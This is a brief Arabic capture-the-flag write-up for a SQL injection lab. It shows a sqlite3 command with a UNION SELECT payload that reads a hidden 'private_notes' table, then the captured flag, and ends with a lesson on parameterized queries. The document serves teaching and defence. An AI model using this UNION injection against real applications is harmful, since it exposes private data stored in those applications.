# حل جدول مش ظاهر

الصفحة بتنفّذ استعلام على عمودين. UNION بيسحب من الجدول التاني.

```bash
sqlite3 challenges/11-sqli/shop.db "SELECT name, price FROM products WHERE id = -1 UNION SELECT note, 0 FROM private_notes;"
```

النتيجة: `FLAG{un10n_s3l3cts_3v3ryth1ng}`

**الدرس:** أي استعلام بيتبني من مدخلات المستخدم لازم يبقى مُعامَل (parameterized). الفرق بين `?` ودمج النص هو الفرق بين موقع سليم وموقع مسروق.
